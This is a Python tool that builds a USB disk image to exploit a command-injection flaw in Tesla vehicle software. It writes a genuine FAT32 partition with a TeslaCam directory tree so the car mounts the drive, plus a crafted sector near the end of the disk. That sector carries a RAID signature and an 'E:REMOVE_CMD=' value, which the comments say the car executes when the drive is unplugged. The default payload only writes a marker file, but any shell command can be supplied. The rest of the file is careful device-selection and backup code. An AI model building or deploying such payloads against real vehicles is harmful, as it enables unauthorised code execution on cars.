#!/usr/bin/env python3
"""
构造「REMOVE_CMD 注入」测试 U 盘（稳妥版 / 含 FAT32 + TeslaCam 目录）。

稳妥版 = 裸载荷扇区 + 一块真正可挂载的 FAT32 分区（内含 TeslaCam 目录树）。
这样车机插入后会把盘当「行车记录仪 U 盘」去挂载，mounterd 必然跑 blkid
读 N-2 扇区，从而导入 E:REMOVE_CMD 环境变量，拔盘触发。

盘面:
  LBA 0            : MBR（一个 FAT32 LBA 分区，0x55AA）
  LBA 2048 ..      : FAT32 分区（BPB + FSInfo + 备份BPB + 2×FAT + 根目录 + TeslaCam 树）
  ... 未分配 ...
  LBA N-2          : ★ 载荷扇区（Intel ISM 签名 + E:REMOVE_CMD=...）
  LBA N-1          : 空白

载荷原理见 README（Tesla-CMD / CVE 报告）。本工具只做「盘」。

用法:
  python3 build_remove_cmd_usb.py --image teslacam.img --size-mb 64
  python3 build_remove_cmd_usb.py --image x.img --cmd '/bin/sh -c "id >/run/usb-cmd-marker"'
  python3 build_remove_cmd_usb.py --hex            # 只看载荷扇区

注意：本文件旧的 --device 整盘镜像写入入口已停用（无 v2 备份/空闲检查/明确确认）。
真实写盘请使用 make_usb.py --device /dev/rdiskN --yes [--force-dedicated]。
真实设备只接受整盘设备名（/dev/rdiskN 或 /dev/diskN），分区名一律拒绝。
"""

import argparse, datetime, errno, hashlib, json, os, re, struct, sys, tempfile, time, zlib

SIG = b"Intel Raid ISM Cfg Sig. "
assert len(SIG) == 24
DEFAULT_CMD = b'/bin/sh -c "printf usb-cmd-ok >/run/usb-cmd-marker"'

BPS = 512                 # bytes per sector
RESERVED = 32             # reserved sectors before FAT (BPB..FSInfo..backup)
NFATS = 2
SPC = 1                   # sectors per cluster (cluster = 1 sector = 512B)
PART_START = 2048
TAIL = 2048               # unallocated sectors at disk end


# ─────────────────────────── 载荷扇区 ───────────────────────────
def build_payload_sector(cmd: bytes) -> bytes:
    payload = SIG + b"\n" + b"E:REMOVE_CMD=" + cmd + b"\n"
    if len(payload) > BPS:
        raise ValueError(f"命令过长: {len(payload)} > {BPS}")
    return payload.ljust(BPS, b"\x00")


# ─────────────────────────── MBR ───────────────────────────
def build_mbr(part_start: int, part_size: int) -> bytes:
    mbr = bytearray(BPS)
    e = 446
    mbr[e:e+4] = b"\x00\xfe\xff\xff"           # status + CHS start(占位)
    mbr[e+4] = 0x0C                             # 类型 FAT32 LBA
    mbr[e+5:e+8] = b"\xfe\xff\xff"             # CHS end(占位)
    mbr[e+8:e+12] = struct.pack("<I", part_start)
    mbr[e+12:e+16] = struct.pack("<I", part_size)
    mbr[510:512] = b"\x55\xaa"
    return bytes(mbr)


# ─────────────────────────── FAT32 几何 ───────────────────────────
def fat32_geometry(part_size: int):
    """按分区大小自动选簇大小(1/2/4/8…)，保证 clusters>=65525 且 FAT32 合法。"""
    spc = 1
    while spc <= 64:
        fat_sz = 1
        while True:
            data_sectors = part_size - RESERVED - NFATS * fat_sz
            if data_sectors <= 0:
                break
            clusters = data_sectors // spc
            need = (clusters + 2) * 4
            need = (need + BPS - 1) // BPS
            if need == fat_sz:
                break
            fat_sz = need
        data_start = RESERVED + NFATS * fat_sz
        clusters = (part_size - data_start) // spc
        if clusters >= 65525:
            return fat_sz, data_start, clusters, spc
        spc *= 2
    raise ValueError(f"分区太小做不了 FAT32（part={part_size} 扇区），把 --size-mb 调大")


# ─────────────────────────── FAT32 结构 ───────────────────────────
def build_boot_sector(part_start: int, part_size: int, fat_sz: int, label: bytes, spc: int = 1) -> bytes:
    bs = bytearray(BPS)
    bs[0:3] = b"\xEB\x58\x90"
    bs[3:11] = b"MSWIN4.1"
    struct.pack_into("<H", bs, 0x0B, BPS)
    bs[0x0D] = spc
    struct.pack_into("<H", bs, 0x0E, RESERVED)
    bs[0x10] = NFATS
    struct.pack_into("<H", bs, 0x11, 0)             # root entries (0 for FAT32)
    struct.pack_into("<H", bs, 0x13, 0)             # total sectors 16
    bs[0x15] = 0xF8                                  # media
    struct.pack_into("<H", bs, 0x16, 0)             # FAT size 16
    struct.pack_into("<H", bs, 0x18, 63)            # spt
    struct.pack_into("<H", bs, 0x1A, 255)           # heads
    struct.pack_into("<I", bs, 0x1C, part_start)    # hidden sectors
    struct.pack_into("<I", bs, 0x20, part_size)     # total sectors 32
    struct.pack_into("<I", bs, 0x24, fat_sz)        # FAT size 32
    struct.pack_into("<H", bs, 0x28, 0)             # ext flags
    struct.pack_into("<H", bs, 0x2A, 0)             # fs version
    struct.pack_into("<I", bs, 0x2C, 2)             # root cluster
    struct.pack_into("<H", bs, 0x30, 1)             # FSInfo sector
    struct.pack_into("<H", bs, 0x32, 6)             # backup boot sector
    bs[0x40] = 0x80                                  # drive number
    bs[0x42] = 0x29                                  # boot signature
    struct.pack_into("<I", bs, 0x43, 0x7E5A2026)     # volume id
    bs[0x47:0x52] = label[:11].ljust(11, b" ")       # volume label
    bs[0x52:0x5A] = b"FAT32   "
    bs[510:512] = b"\x55\xaa"
    return bytes(bs)


def build_fsinfo(free_count: int = 0xFFFFFFFF, next_free: int = 0xFFFFFFFF) -> bytes:
    s = bytearray(BPS)
    struct.pack_into("<I", s, 0, 0x41615252)
    struct.pack_into("<I", s, 484, 0x61417272)
    struct.pack_into("<I", s, 488, free_count)
    struct.pack_into("<I", s, 492, next_free)
    struct.pack_into("<H", s, 510, 0xAA55)
    return bytes(s)


def dirent(name11: bytes, attr: int, cluster: int, size: int = 0) -> bytes:
    e = bytearray(32)
    e[0:11] = name11
    e[11] = attr
    # 时间/日期：2026-01-01 00:00:00
    date = ((2026 - 1980) << 9) | (1 << 5) | 1
    struct.pack_into("<H", e, 14, 0)        # crt time
    struct.pack_into("<H", e, 16, date)     # crt date
    struct.pack_into("<H", e, 18, date)     # last access date
    struct.pack_into("<H", e, 20, 0)        # cluster hi
    struct.pack_into("<H", e, 22, 0)        # wrt time
    struct.pack_into("<H", e, 24, date)     # wrt date
    struct.pack_into("<H", e, 26, cluster & 0xFFFF)  # cluster lo
    struct.pack_into("<I", e, 28, size)
    return bytes(e)


def name83(name: str) -> bytes:
    name = name.upper()
    base, _, ext = name.partition(".")
    return (base[:8].ljust(8) + ext[:3].ljust(3)).encode("ascii")


def _short_83(longname: str) -> bytes:
    """为长名生成唯一 8.3 短名：<=8 且无扩展则直接用；否则 6 字符 + ~1。"""
    up = longname.upper()
    base, _, ext = up.partition(".")
    base = "".join(c for c in base if c not in ' "*/:<>?\\|+,;=[]')
    ext = "".join(c for c in ext if c not in ' "*/:<>?\\|+,;=[]')[:3]
    if len(base) <= 8 and len(longname) <= 8:
        return (base.ljust(8) + ext.ljust(3)).encode("ascii")
    base = base[:6]
    return (base.ljust(6) + "~1" + ext.ljust(3)).encode("ascii")


def _lfn_checksum(short11: bytes) -> int:
    s = 0
    for c in short11:
        s = (((s & 1) << 7) + (s >> 1) + c) & 0xFF
    return s


def _lfn_entries(longname: str, short11: bytes) -> bytes:
    """生成 LFN 长文件名项（按磁盘顺序=逆序），后面接短名项。"""
    cs = _lfn_checksum(short11)
    cus = [ord(ch) for ch in longname]
    cus.append(0x0000)                          # 终止符
    while len(cus) % 13 != 0:
        cus.append(0xFFFF)
    n = len(cus) // 13
    # LFN 13 个 UTF-16 字符在项内的三段落位（不连续！）
    offs = [1, 3, 5, 7, 9, 14, 16, 18, 20, 22, 24, 28, 30]
    raw = []
    for i in range(n):
        seq = i + 1
        e = bytearray(32)
        e[0] = seq | (0x40 if seq == n else 0x00)   # 序号，末项置 0x40
        e[11] = 0x0F                                 # LFN 属性
        e[12] = 0x00                                 # type
        e[13] = cs                                   # 短名校验和
        e[26] = 0x00                                 # first cluster = 0
        e[27] = 0x00
        for j in range(13):
            struct.pack_into("<H", e, offs[j], cus[i * 13 + j])
        raw.append(bytes(e))
    raw.reverse()                                # 逆序写盘
    return b"".join(raw)


def dir_entry(longname: str, cluster: int) -> bytes:
    """长名目录项 = LFN 项 + 8.3 项（attr=目录）。"""
    short11 = _short_83(longname)
    return _lfn_entries(longname, short11) + dirent(short11, 0x10, cluster)


def build_partition(part_start: int, part_size: int, label: bytes) -> bytes:
    fat_sz, data_start, clusters, spc = fat32_geometry(part_size)
    part = bytearray(part_size * BPS)

    def wrt(lba_in_part, data):
        off = lba_in_part * BPS
        part[off:off + len(data)] = data

    bs = build_boot_sector(part_start, part_size, fat_sz, label, spc)
    wrt(0, bs)
    free = clusters - 5
    wrt(1, build_fsinfo(free, 7))
    wrt(6, bs)                      # 备份引导
    wrt(7, build_fsinfo(free, 7))   # 备份 FSInfo

    # ── FAT ──
    fat = bytearray(fat_sz * BPS)
    struct.pack_into("<I", fat, 0, 0x0FFFFFF8)
    struct.pack_into("<I", fat, 4, 0x0FFFFFFF)
    # 预留簇: 2=根, 3=TESLACAM, 4=RECENTCLIPS, 5=SAVEDCLIPS, 6=SENTRYCLIPS
    for c in (2, 3, 4, 5, 6):
        struct.pack_into("<I", fat, c * 4, 0x0FFFFFFF)
    wrt(RESERVED, bytes(fat))                 # FAT#1
    wrt(RESERVED + fat_sz, bytes(fat))        # FAT#2

    def cluster_lba(c):
        return data_start + (c - 2) * spc

    def write_dir(c, entries: bytes):
        buf = entries.ljust(spc * BPS, b"\x00")
        wrt(cluster_lba(c), buf)

    # 根目录：TeslaCam（带 LFN 精确大小写）
    root = dir_entry("TeslaCam", 3)
    write_dir(2, root)

    # TeslaCam：必须含 . 和 ..，再放三个子目录
    tc = (dirent(b".          ", 0x10, 3)          # . -> 自身 cluster 3
          + dirent(b"..         ", 0x10, 0)        # .. -> 根(按规范写 0)
          + dir_entry("RecentClips", 4)
          + dir_entry("SavedClips", 5)
          + dir_entry("SentryClips", 6))
    write_dir(3, tc)

    # 各子目录：. 和 ..
    for c in (4, 5, 6):
        d = dirent(b".          ", 0x10, c) + dirent(b"..         ", 0x10, 3)
        write_dir(c, d)

    return bytes(part)


# ─────────────────────────── 整盘镜像 ───────────────────────────
def make_image(path: str, size_mb: int, sec: bytes, label: bytes):
    total = size_mb * 1024 * 1024 // BPS
    part_size = total - PART_START - TAIL
    if part_size <= 0:
        raise ValueError("镜像太小")
    part = build_partition(PART_START, part_size, label)
    with open(path, "wb") as f:
        f.write(build_mbr(PART_START, part_size))
        f.seek(PART_START * BPS)
        f.write(part)
        f.truncate(total * BPS)
        f.seek((total - 2) * BPS)
        f.write(sec)
    print(f"[+] 镜像: {path}  ({size_mb} MB)")
    print(f"    总扇区 N={total}  N-2={total-2}  载荷偏移=0x{(total-2)*BPS:X}")
    print(f"    FAT32 分区: 起始LBA {PART_START}, 扇区数 {part_size}")
    print(f"    分区内: TeslaCam/{{RecentClips,SavedClips,SentryClips}}")


def write_device(dev: str, img: str, yes: bool):
    img_sz = os.path.getsize(img)
    if not yes:
        sys.exit(f"将把 {img} 整盘写入 {dev}（会清空该盘！）。确认加 --yes")
    with open(dev, "r+b") as d:
        d.seek(0, os.SEEK_END)
        dev_sz = d.tell()
        if dev_sz < img_sz:
            sys.exit(f"设备 {dev_sz} 字节 < 镜像 {img_sz}，空间不足")
        d.seek(0)
        with open(img, "rb") as f:
            while True:
                chunk = f.read(4 * 1024 * 1024)
                if not chunk:
                    break
                d.write(chunk)
        d.flush(); os.fsync(d.fileno())
    print(f"[+] 已整盘写入 {dev}（{img_sz} 字节）")


def dump_hex(sec: bytes):
    for i in range(0, BPS, 16):
        row = sec[i:i+16]
        asc = ''.join(chr(b) if 32 <= b < 127 else '.' for b in row)
        print("%04X  %-47s  %s" % (i, ' '.join('%02x' % b for b in row), asc))


def main():
    ap = argparse.ArgumentParser(description="构造 REMOVE_CMD 注入测试 U 盘(稳妥版: FAT32+TeslaCam)")
    ap.add_argument("--hex", action="store_true")
    ap.add_argument("--image", metavar="IMG")
    ap.add_argument("--size-mb", type=int, default=64)
    ap.add_argument("--device", metavar="DEV")
    ap.add_argument("--yes", action="store_true")
    ap.add_argument("--cmd", default=None)
    ap.add_argument("--label", default="TESLACAM")
    a = ap.parse_args()

    cmd = a.cmd.encode() if a.cmd else DEFAULT_CMD
    sec = build_payload_sector(cmd)
    label = a.label.encode()

    if a.hex:
        print("== 载荷扇区(512B) =="); dump_hex(sec)
        print("\n== E:REMOVE_CMD 值 ==\n  " + cmd.decode(errors="replace"))
        return
    if a.image:
        make_image(a.image, a.size_mb, sec, label)
        return
    if a.device:
        sys.exit('旧的 --device 整盘镜像写入入口已停用：无 v2 备份、目标空闲检查与明确确认；'
                 '请改用 make_usb.py --device /dev/rdiskN --yes [--force-dedicated]')
    ap.print_help()


if __name__ == "__main__":
    main()


# ─────────────────── 真实设备：只写末 512B（不保证保留原文件）───────────────────
import subprocess as _sp
import plistlib as _plist
import re as _re


def _base_disk(dev: str) -> str:
    """整串严格匹配整盘设备名；分区（disk12s3）或任何尾随字符在查询/卸载前拒绝。"""
    if not isinstance(dev, str):
        raise ValueError('设备名必须是字符串')
    m = _re.fullmatch(r'(?:/dev/)?(r?disk\d+)', dev)
    if not m:
        raise ValueError('只支持整盘设备名（/dev/rdiskN 或 /dev/diskN），拒绝分区/非法设备名: %r' % dev)
    return m.group(1)


def media_identity(info: dict) -> str:
    """稳定介质标识（hex sha256）。优先 DiskUUID/VolumeUUID/MediaUUID；
    没有 UUID 时回落到型号+容量+块长（id_source=attributes，身份不足，禁止操作）。
    缺少型号/UUID/容量返回空串（身份不明）。"""
    uuid = str(info.get('uuid') or '').strip()
    if not is_valid_uuid(uuid):
        uuid = ''
    name = str(info.get('media_name') or '').strip()
    total = int(info.get('total_bytes') or 0)
    bps = int(info.get('bps') or 0)
    if total <= 0 or bps <= 0 or (not uuid and not name):
        return ''
    canon = 'mac|uuid=%s|name=%s|total=%d|bps=%d' % (uuid, name, total, bps)
    return hashlib.sha256(canon.encode('utf-8')).hexdigest()


_UUID_RE = re.compile(r'^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$')
_PLACEHOLDER_IDS = {'none', 'unknown', 'n/a', 'na', 'null', 'nil', 'default',
                    'not set', 'notset', '00000000', 'ffffffff'}


def is_valid_uuid(u) -> bool:
    """严格 UUID 格式，并拒绝全零/全 F 等占位值。"""
    if not isinstance(u, str):
        return False
    t = u.strip()
    if not _UUID_RE.match(t):
        return False
    digits = t.replace('-', '').lower()
    if set(digits) <= {'0'} or set(digits) <= {'f'}:
        return False
    return True


def identity_strength(info: dict) -> str:
    """uuid = 唯一标识充分；attributes = 仅型号+容量+块长，身份不足；空串 = 身份不明。"""
    if is_valid_uuid(str(info.get('uuid') or '').strip()):
        return 'uuid'
    if str(info.get('media_name') or '').strip():
        return 'attributes'
    return ''


def disk_info(dev: str) -> dict:
    """读磁盘真实物理容量(优先 TotalSize)、块长、型号与稳定介质标识。"""
    base = _base_disk(dev)
    diskname = base.replace('rdisk', 'disk')
    out = _sp.run(['diskutil', 'info', '-plist', '/dev/' + diskname], capture_output=True)
    pl = _plist.loads(out.stdout)
    total = int(pl.get('TotalSize') or pl.get('Size') or 0)
    bps = int(pl.get('DeviceBlockSize') or 512)
    media_name = str(pl.get('MediaName') or pl.get('IORegistryEntryName') or '').strip()
    model = media_name or diskname
    uuid = ''
    for k in ('DiskUUID', 'VolumeUUID', 'MediaUUID'):
        v = pl.get(k)
        if v is not None:
            t = str(v).strip()
            if t:
                uuid = t if is_valid_uuid(t) else ''
                break
    info = dict(
        node='/dev/' + base,
        raw='/dev/' + diskname.replace('disk', 'rdisk', 1),
        model=str(model).strip(), total_bytes=total, bps=bps,
        sectors=total // 512,
        media_name=media_name, uuid=uuid,
        id_source=identity_strength(dict(uuid=uuid, media_name=media_name)),
        internal=bool(pl.get('Internal')),
        os_internal=bool(pl.get('OSInternalMedia')),
        whole_disk=bool(pl.get('WholeDisk', True)),
        content=str(pl.get('Content') or ''),
        removable=bool(pl.get('RemovableMedia') or pl.get('Removable')),
        readonly_media=bool(pl.get('ReadOnlyMedia')),
        writable_media=pl.get('WritableMedia') if isinstance(pl.get('WritableMedia'), bool) else None,
    )
    info['media_id'] = media_identity(info)
    return info


def eligible_reason(info: dict) -> str:
    """返回不可用原因；空串表示该盘可用于本工具（外接整盘、有 UUID、可写、介质有效）。"""
    if info.get('internal') or info.get('os_internal'):
        return '内置/系统盘，已排除'
    if not info.get('whole_disk', True):
        return '不是整盘设备，已排除'
    bps = int(info.get('bps') or 0)
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        return '块长 %d 字节不受支持（光学/特殊介质），已排除' % bps
    if int(info.get('total_bytes') or 0) < 4 * 512:
        return '容量过小，已排除'
    if not (info.get('media_id') or media_identity(info)):
        return '无法确定介质标识，已排除'
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        return '介质标识不足（缺少 UUID，仅型号+容量+块长相同），已排除'
    if info.get('readonly_media') is True or info.get('writable_media') is False:
        return '只读介质，已排除'
    if info.get('writable_media') is not True:
        return '无法确认可写（diskutil 未返回 WritableMedia=True），已排除'
    return ''


def _external_physical_nodes():
    """枚举外接物理盘节点用于唯一性核对；命令失败返回 None（未知）。"""
    r = _sp.run(['diskutil', 'list', 'external', 'physical'], capture_output=True, text=True)
    if r.returncode != 0:
        return None
    nodes = []
    for line in (r.stdout or '').splitlines():
        if '/dev/disk' in line:
            tok = line[line.index('/dev/disk'):].split()[0]
            if tok not in nodes:
                nodes.append(tok)
    return nodes


def _disk_key(node) -> str:
    """把 /dev/disk9 与 /dev/rdisk9 归一为同一整盘键；非标准路径按原串比较（测试夹具）。"""
    m = _re.fullmatch(r'/dev/(r?disk\d+)', str(node or ''))
    if m:
        return m.group(1).replace('rdisk', 'disk')
    return str(node or '')


def _norm_uuid(u) -> str:
    t = str(u or '').strip().lower().replace('-', '')
    return t if is_valid_uuid(u) else ''


def _confirm_unique_identity(info: dict):
    """确认目标在枚举结果中且没有另一块外接盘使用相同规范化 UUID。返回 (ok, why)。"""
    peers = _external_physical_nodes()
    if peers is None:
        return False, '无法枚举外接物理盘以确认介质标识唯一性'
    cur_id = info.get('media_id') or media_identity(info)
    if not cur_id:
        return False, '无法确定当前盘的介质标识'
    self_key = _disk_key(info.get('node'))
    if not peers:
        return False, '外接物理盘枚举结果为空，无法确认目标盘唯一性'
    peer_keys = [_disk_key(p) for p in peers]
    if self_key not in peer_keys:
        return False, '目标盘 %s 不在外接物理盘枚举结果中（可能是别名/分区或枚举不完整）' % info.get('node')
    cur_uuid = _norm_uuid(info.get('uuid'))
    if not cur_uuid:
        return False, '无法确认当前盘的可靠 UUID，无法确认介质唯一性'
    for peer, pk in zip(peers, peer_keys):
        if pk == self_key:
            continue
        try:
            p = disk_info(peer)
        except Exception as e:
            return False, '无法读取其它外接盘 %s 的身份信息（%s）' % (peer, e)
        p_uuid = _norm_uuid(p.get('uuid'))
        if not p_uuid:
            return False, '无法确认其它外接盘 %s 的可靠 UUID，无法确认唯一性' % peer
        if p_uuid == cur_uuid:
            return False, ('检测到多个外接物理盘使用相同 UUID（%s 与 %s，可能克隆卷或同读卡器换卡），'
                           '无法区分物理介质' % (info.get('node'), peer))
    return True, ''


def validate_target(dev: str, info: dict = None) -> dict:
    """写入与恢复共用的目标复核：拒绝内置/系统盘、分区设备、只读/未知、弱身份、占位/重复标识、异常介质。"""
    info = info or disk_info(dev)
    if info.get('internal') or info.get('os_internal'):
        raise IOError('拒绝操作内置/系统盘：%s。请选择外接 U 盘。' % info.get('node'))
    if not info.get('whole_disk', True):
        raise IOError('拒绝操作分区设备：%s。请选择整盘设备（/dev/rdiskN 或 /dev/diskN）。' % info.get('node'))
    bps = int(info.get('bps') or 0)
    if bps < 512 or bps > 65536 or (bps & (bps - 1)) != 0:
        raise IOError('不支持的介质块长（%d 字节），已拒绝操作：%s' % (bps, info.get('node')))
    if int(info.get('total_bytes') or 0) < 4 * 512:
        raise IOError('磁盘容量过小，无法定位末尾扇区：%s' % info.get('node'))
    if (info.get('id_source') or identity_strength(info)) != 'uuid':
        raise IOError('该盘缺少可靠介质标识（UUID），仅型号+容量+块长相同无法唯一确认，'
                      '已拒绝操作：%s' % info.get('node'))
    if not (info.get('media_id') or media_identity(info)):
        raise IOError('无法确定介质标识（缺少型号/UUID/容量），已拒绝操作：%s' % info.get('node'))
    if info.get('readonly_media') is True or info.get('writable_media') is False:
        raise PermissionError('该盘被系统标记为只读（WritableMedia=%s, ReadOnlyMedia=%s）。'
                              '常见于 SD 卡物理写保护开关打开、或读卡器锁死，换一个 U 盘即可'
                              % (info.get('writable_media'), info.get('readonly_media')))
    if info.get('writable_media') is not True:
        raise IOError('无法确认该盘可写（diskutil 未返回 WritableMedia=True），已拒绝操作：%s'
                      % info.get('node'))
    # 确认物理介质标识唯一：不能枚举、目标未在枚举中或无法确认其它外接盘时停止操作
    ok, why = _confirm_unique_identity(info)
    if not ok:
        raise IOError(why + '，已拒绝操作：%s' % info.get('node'))
    return info


class IdentityMismatch(IOError):
    """确认后设备身份或几何发生变化（换盘/编号复用/容量变化）。"""


class BackupConflict(IOError):
    """已有原始备份需要覆盖确认；state/candidate/layout_sha 绑定当时实测状态与候选。"""
    def __init__(self, msg, state='needs_confirm', candidate='', layout_sha=''):
        super().__init__(msg)
        self.state = state
        self.candidate = candidate
        self.layout_sha = layout_sha


class BackupStateError(IOError):
    """备份目录或候选无法核实（dir_error/uncertain/ambiguous），需人工核对。"""
    def __init__(self, msg, state='uncertain'):
        super().__init__(msg)
        self.state = state


def _geometry(info: dict):
    bps = int(info['bps'] or 512)
    sector_off, in_sector, lba = _payload_offset(int(info['total_bytes']), bps)
    return bps, sector_off, in_sector, lba


def _check_expect(dev: str, info: dict, expect: dict = None):
    if not expect:
        return
    bps, sector_off, in_sector, lba = _geometry(info)
    cur_id = info.get('media_id') or media_identity(info)
    diffs = []
    if 'media_id' in expect and expect['media_id'] != cur_id:
        diffs.append('介质标识')
    if 'total_bytes' in expect and int(expect['total_bytes']) != int(info['total_bytes']):
        diffs.append('容量')
    if 'bps' in expect and int(expect['bps']) != bps:
        diffs.append('块长')
    if 'lba' in expect and int(expect['lba']) != lba:
        diffs.append('目标 LBA')
    if 'in_sector' in expect and int(expect['in_sector']) != in_sector:
        diffs.append('块内偏移')
    if diffs:
        raise IdentityMismatch('设备身份/几何与确认时不一致（%s 已变化：%s），已取消操作（未修改原盘）。'
                               % ('、'.join(diffs), dev))


BACKUP_DIR = os.environ.get('TESLA_ROOTSSH_BACKUP_DIR') or '/Library/Application Support/TeslaRootSSH/backups'


class BackupAccessError(IOError):
    """共享备份目录真实权限拒绝（EACCES/EPERM，仅此情况可由普通用户预检推迟到提权端）。"""


def backup_root(create: bool = True) -> str:
    """备份目录统一为系统级路径；仅属主可读写（目录 0700、备份文件 0600）。
    TESLA_ROOTSSH_BACKUP_DIR 仅用于测试注入；预检只读且不创建目录。"""
    d = os.environ.get('TESLA_ROOTSSH_BACKUP_DIR') or BACKUP_DIR
    if create:
        try:
            os.makedirs(d, exist_ok=True)
            if not os.path.isdir(d):
                raise IOError('备份路径不是目录：%s' % d)
            os.chmod(d, 0o700)
            if (os.stat(d).st_mode & 0o077) != 0:
                raise IOError('无法限制备份目录权限为仅属主可读写：%s' % d)
        except OSError as e:
            raise IOError('无法创建/设置备份目录（%s）：%s' % (d, e))
        except Exception:
            raise
    return d


def _tighten_backup_permissions():
    """实际提权操作前仅收紧本工具管理的常规 v6 备份(.bak)与 v6 归档(.bak.old*)：
    目录目标 0700、文件目标 0600 并精确核对；跳过无关文件/子目录与仅保留路径的旧版文件。"""
    root = backup_root(create=False)
    try:
        names = os.listdir(root)
    except FileNotFoundError:
        return
    except OSError as e:
        raise IOError('无法枚举备份目录检查权限（%s）：%s；请人工核对' % (root, _err_text(e)))
    errs = []
    try:
        os.chmod(root, 0o700)
        if (os.stat(root).st_mode & 0o777) != 0o700:
            raise OSError('目录权限仍非 0700')
    except OSError as e:
        errs.append('目录 %s（%s）' % (root, _err_text(e)))
    magic = BACKUP_MAGIC
    for name in names:
        p = os.path.join(root, name)
        if os.path.isdir(p):
            continue  # 无关子目录跳过，不阻止操作
        is_bak = name.endswith('.bak')
        is_arch = '.bak.old' in name
        if not (is_bak or is_arch):
            continue  # notes.txt 等无关文件跳过
        try:
            with open(p, 'rb') as f:
                head = f.read(len(magic))
        except Exception as e:
            errs.append('文件 %s（无法读取判断是否本工具 v6 文件：%s）' % (p, _err_text(e)))
            continue
        if head != magic:
            continue  # 旧版/裸件仅保留路径，不改写内容或权限
        try:
            os.chmod(p, 0o600)
            if (os.stat(p).st_mode & 0o777) != 0o600:
                raise OSError('文件权限仍非 0600')
        except OSError as e:
            errs.append('文件 %s（%s）' % (p, _err_text(e)))
    if errs:
        raise IOError('无法收紧本工具管理的备份目录/文件权限（目录 0700、v6 原件/归档 0600）：%s；'
                      '请人工核对（未修改原盘）' % '；'.join(errs))


def _payload_offset(total_bytes: int, bps: int):
    """载荷落点：沿用「总扇区(512) - 2」语义，再对齐到设备真实扇区边界。
    返回 (扇区偏移字节, 扇区内偏移, LBA)。"""
    off = (total_bytes // 512 - 2) * 512
    sector_off = off // bps * bps
    return sector_off, off - sector_off, sector_off // bps


# ─────────────────── 备份格式 v6（单原件 + 头部完整性/稳定标识；旧版本不兼容仅列出路径）───────────────────
LOCK_DIR = '/tmp/tesla-rootssh-locks'
BACKUP_MAGIC = b"TRSBAK6\n"
BACKUP_MAGIC_V2 = b"TRSBAK2\n"
BACKUP_MAGIC_V3 = b"TRSBAK3\n"
BACKUP_MAGIC_V4 = b"TRSBAK4\n"
BACKUP_MAGIC_V5 = b"TRSBAK5\n"
BACKUP_FORMAT = "trs-bak-6"
BACKUP_FORMAT_V2 = "trs-bak-2"
BACKUP_FORMAT_V3 = "trs-bak-3"
BACKUP_FORMAT_V4 = "trs-bak-4"
BACKUP_FORMAT_V5 = "trs-bak-5"
_HEX32 = set('0123456789abcdef')
_HEADER_KEYS = (
    'bps', 'created', 'created_epoch', 'data_len', 'device', 'format',
    'id_source', 'identity_key', 'in_sector', 'lba', 'layout_sha256',
    'media_id', 'media_name', 'payload_sha256', 'post_sha256',
    'sector_offset', 'sha256', 'total_bytes',
)


def _is_int(v) -> bool:
    return isinstance(v, int) and not isinstance(v, bool)


def _is_hex(v, n) -> bool:
    return isinstance(v, str) and len(v) == n and all(c in _HEX32 for c in v.lower())


def _is_hex64(v) -> bool:
    return _is_hex(v, 64)


def _sha256_hex(data: bytes) -> str:
    return hashlib.sha256(bytes(data)).hexdigest()


def _now_fields():
    now = time.time()
    return time.strftime('%Y-%m-%dT%H:%M:%S', time.localtime(now)), int(now)


def _validate_created(created, epoch):
    if not isinstance(created, str) or not isinstance(epoch, int) or isinstance(epoch, bool):
        raise ValueError('备份时间字段类型错误')
    try:
        dt = datetime.datetime.strptime(created, '%Y-%m-%dT%H:%M:%S')
    except Exception:
        raise ValueError('备份时间字段格式无效（需为 YYYY-MM-DDTHH:MM:SS）：%r' % (created,))
    if dt.strftime('%Y-%m-%dT%H:%M:%S') != created:
        raise ValueError('备份时间字段格式无效：%r' % (created,))
    if epoch <= 0 or epoch > 4102444800:
        raise ValueError('备份时间戳数值无效：%r' % (epoch,))


def _old_format_error(fmt):
    if fmt in (BACKUP_FORMAT_V2, BACKUP_FORMAT_V3, BACKUP_FORMAT_V4, BACKUP_FORMAT_V5):
        return ('旧版备份不兼容（发现旧格式 %s，当前仅支持 %s）；请保留旧件并人工核对，'
                '重新制作备份只能备份当前盘面、无法找回历史内容' % (fmt, BACKUP_FORMAT))
    return ''


def _err_text(e):
    return getattr(e, 'strerror', None) or str(e) or e.__class__.__name__


def _header_integrity(header) -> str:
    """跨语言一致：长度前缀 UTF-8 编码的固定字段顺序摘要，覆盖 media_id/稳定标识等全部头部元数据。"""
    out = "trs-bak-header-v1\n"
    for k in _HEADER_KEYS:
        if k not in header:
            raise ValueError('备份头完整性字段缺失：%s' % k)
        v = header[k]
        if isinstance(v, bool) or not isinstance(v, (str, int)):
            raise ValueError('备份头完整性字段类型错误：%s' % k)
        sv = str(v)
        b = sv.encode('utf-8')
        out += '%s:%d:%s\n' % (k, len(b), sv)
    return _sha256_hex(out.encode('utf-8'))


def _backup_candidate_token(header) -> str:
    """确认绑定的候选标识：覆盖决定候选身份的元数据。"""
    keys = ('media_id', 'media_name', 'total_bytes', 'bps', 'lba', 'in_sector',
            'sector_offset', 'created', 'created_epoch', 'device', 'layout_sha256',
            'post_sha256', 'payload_sha256', 'sha256')
    out = "trs-bak-candidate-v1\n"
    for k in keys:
        v = header.get(k, '')
        if v is None:
            v = ''
        sv = str(v)
        b = sv.encode('utf-8')
        out += '%s:%d:%s\n' % (k, len(b), sv)
    return _sha256_hex(out.encode('utf-8'))


def _state_confirmed(expected_state, actual_state) -> bool:
    return bool(expected_state) and expected_state == actual_state


def _validate_header_types(header) -> dict:
    """严格校验 v6 原始备份头字段类型、值域与头部完整性；任何异常抛 ValueError。"""
    if not isinstance(header, dict):
        raise ValueError('备份文件头格式错误')
    old = _old_format_error(header.get('format'))
    if old:
        raise ValueError(old)
    str_fields = ('format', 'identity_key', 'media_id', 'media_name', 'id_source', 'created',
                  'sha256', 'device', 'layout_sha256', 'post_sha256', 'payload_sha256',
                  'header_sha256')
    for k in str_fields:
        if k not in header or not isinstance(header[k], str):
            raise ValueError('备份文件头字段 %s 缺失或类型错误' % k)
    int_fields = ('total_bytes', 'bps', 'lba', 'in_sector', 'sector_offset',
                  'data_len', 'created_epoch')
    for k in int_fields:
        if k not in header or not _is_int(header[k]):
            raise ValueError('备份文件头字段 %s 缺失或类型错误' % k)
    if header['format'] != BACKUP_FORMAT:
        raise ValueError('不支持的备份格式：%r' % (header['format'],))
